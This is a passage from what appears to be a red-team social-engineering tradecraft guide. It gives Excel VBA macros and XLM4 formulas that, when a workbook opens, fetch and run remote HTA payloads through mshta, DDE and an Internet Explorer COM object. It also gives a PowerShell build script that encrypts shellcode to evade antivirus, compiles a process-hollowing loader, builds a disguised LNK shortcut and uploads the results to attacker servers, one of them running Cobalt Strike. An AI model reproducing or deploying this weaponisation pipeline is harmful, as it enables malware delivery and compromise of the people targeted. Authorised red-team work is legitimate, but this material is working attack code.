        ActiveWorkbook.Worksheets(2).Activate
    End If
End Sub
```

### DDE - COM - Excel.ChartApplication (same as above)

```

```

```
Private Sub Workbook_Open()
    sh
    mpe
End Sub


Sub mpe()
    Set obj = CreateObject("Excel.ChartApplication")
    obj.DisplayAlerts = False
    obj.DDEInitiate "cmd", "/c c:\Windows\System32\mshta.exe http://www.hidden.com.au/cert.hta"
End Sub


Sub sh()
    If ActiveWorkbook.Worksheets(1).Visible Then
        Dim mehcount As Integer
        Dim I As Integer
        mehcount = ActiveWorkbook.Worksheets.Count
        For I = 1 To mehcount
            ActiveWorkbook.Worksheets(I).Visible = True
        Next I
        ActiveWorkbook.Worksheets(1).Visible = False
        ActiveWorkbook.Worksheets(2).Activate
    End If
End Sub
```

```

```

### COM - IE download and Run

```
Private Sub Workbook_Open()
    Call sh
    fn_write_to_text_Click
End Sub

Sub sh()
    If ActiveWorkbook.Worksheets(1).Visible Then
        Dim mehcount As Integer
        Dim I As Integer
        mehcount = ActiveWorkbook.Worksheets.Count
        For I = 1 To mehcount
            ActiveWorkbook.Worksheets(I).Visible = True
        Next I
        ActiveWorkbook.Worksheets(1).Visible = False
        ActiveWorkbook.Worksheets(2).Activate
    End If
End Sub


Private Sub fn_write_to_text_Click()
Dim objIE As Object
Set objIE = CreateObject("InternetExplorer.Application")
With objIE
.Visible = False
.Navigate "http://www.hidden.com.au/cert.hta"
Do While .ReadyState <> 4: DoEvents: Loop
.Quit
End With
End Sub
---
```

### XLM4 (Download file)

`This will automatically download the malware zip file.   
Pretext has to build upon this obviously.  
  
Set the following content into the first cell:`

|  |
| --- |
| =EXEC("cmd /c start <http://www.hidden.com.au/cert.zip>") |

```

```

### XLM4 (Execute .HTA)

```

```

`This will automatically execute our .HTA payload.  
Pretext has to build upon this obviously.  
  
Set the following content into the first cell:`

|  |
| --- |
| =EXEC("C:\Windows\System32\mshta.exe <http://www.hidden.com.au/hollow.hta>") |

```

```

```

```

```

```

# CI/CD

Payloads were getting flagged AVs so we had to change our encryption/decryption on the fly. The following PowerShell script was developed.

Goal is that the consultant will just alter the encryption mechanisms (to evade antivirus) and the PowerShell script will rebuild all weaponisation and upload it to correct places.

Calling this CI/CD is a misnomer; this is how they did CI/CD in ancient Greece.

How to execute: Right-click -> Run with Powershell

## Code

```
cd D:\bus\payloads\certreq
rmdir output -recurse
mkdir output

##### Global variables #####
$dir_work = (Get-Item .).FullName
$cs_payload = $dir_work + '\skeletons\payload-64bit.cs'
$cs_hollow = $dir_work + '\skeletons\hollow.cs'
$cs_xoror = $dir_work + '\skeletons\xoror.cs'

$csc = 'C:\Windows\Microsoft.NET\Framework\v4.0.30319\csc.exe'


#####################
##### xoror.exe #####
#####################

# Remove previous payloads from xoror
$line2remove = ( gci $cs_xoror | select-string -Pattern 'byte\[\] buf' |select LineNumber | select -first 1 |Select-Object -ExpandProperty linenumber)
$temp_xoror = $dir_work + "\xoror.cs"
Set-Content -Path $temp_xoror -Value (get-content -Path $cs_xoror | Select-String -Pattern '/* length:' -NotMatch)
Set-Content -Path $temp_xoror -Value (get-content -Path $temp_xoror | Select-String -Pattern 'new byte\[\d+\]' -NotMatch)

# Substitute with latest payload - Removed 2 lines
$payload = (Get-Content $cs_payload)
$fileContent = Get-Content $temp_xoror
$fileContent[$line2remove-2] += $payload
$fileContent | Set-Content $temp_xoror

# Compile xoror with new payload
& $csc /out:xoror.exe /platform:x64 /Target:exe $temp_xoror
& .\xoror.exe | set-clipboard
$encrypted_payload = get-clipboard


######################
##### hollow.exe #####
######################

# Remove previous payloads from hollow
$line2remove = ( gci $cs_hollow | select-string -Pattern 'byte\[\] buf' |select LineNumber | select -first 1 |Select-Object -ExpandProperty linenumber)
$temp_hollow = $dir_work + "\hollow.cs"
Set-Content -Path $temp_hollow -Value (get-content -Path $cs_hollow | Select-String -Pattern 'byte\[\] buf ' -NotMatch)

# Substitute with encrypted payload from xoror - Removed 1 line
$fileContent = Get-Content $temp_hollow
$OFS = "`n"
$fileContent[$line2remove-2] += $OFS
$fileContent[$line2remove-2] += $encrypted_payload
$fileContent | Set-Content $temp_hollow

# Compile hollow.exe
& $csc /out:output\hollow.exe /platform:x64 /Target:winexe $temp_hollow


Remove-item xoror.*
Remove-item hollow.cs

Write-host "[+] hollow.exe compiled"

########################
#### Weaponise LNK #####
########################
copy skeletons\skeleton.hta output\cert.hta

$weaponLNK = 'cert.lnk'

$WshShell = New-Object -comObject WScript.Shell
$Shortcut = $WshShell.CreateShortcut($weaponLNK)
$Shortcut.TargetPath = "c:\Windows\System32\mshta.exe "
$Shortcut.IconLocation = "%SystemRoot%\System32\Shell32.dll,23"
$Shortcut.IconLocation = "%systemroot%\system32\ieframe.dll,9"
$Shortcut.Arguments = ' http://www.hidden.com.au/cert.hta'
$Shortcut.WindowStyle = 7
$Shortcut.Save()

Move-Item cert.lnk output\cert.lnk
Write-host "[+] $weaponLNK ready"


###############################
##### Compress LNK to ZIP #####
###############################
cd output

$compress = @{
  Path = "cert.lnk"
  CompressionLevel = "Fastest"
  DestinationPath = "cert.zip"
}
Compress-Archive @compress

Write-host "[+] HTA compressed"


##########################
#### Upload Weaponry #####
##########################

# Main weaponisation
scp -i C:\Users\paina\vps.cer D:\bus\payloads\certreq\output\cert.hta ubuntu@www.hidden.com.au:~/uploads/
scp -i C:\Users\paina\vps.cer D:\bus\payloads\certreq\output\cert.lnk ubuntu@www.hidden.com.au:~/uploads/
scp -i C:\Users\paina\vps.cer D:\bus\payloads\certreq\output\cert.zip ubuntu@www.hidden.com.au:~/uploads/
scp -i C:\Users\paina\vps.cer D:\bus\payloads\certreq\output\hollow.exe ubuntu@www.hidden.com.au:~/uploads/
ssh -i C:\Users\paina\vps.cer ubuntu@www.hidden.com.au "sudo cp ~/uploads/* /var/www/html/"

# Persistence script to be executed by silly ./agscript. Needs hollow.exe next to it apparently.
scp -i C:\Users\paina\vps.cer D:\bus\payloads\certreq\output\hollow.exe ubuntu@35.156.21.137:/home/ubuntu/uploads/
scp -i C:\Users\paina\vps.cer "D:\bus\payloads\certreq\skeletons\persist.cna" ubuntu@35.156.21.137:/home/ubuntu/uploads/
ssh -i C:\Users\paina\vps.cer ubuntu@35.156.21.137 "sudo cp /home/ubuntu/uploads/* /home/ubuntu/cobaltstrike/uploads/"

Write-host "[+] Weapons uploaded."
```

# Lessons learned

In order to deliver quality Social Engineering projects, tradecraft development is a must, *prior* to project commencement. Goal is repeatability and automation through CI/CD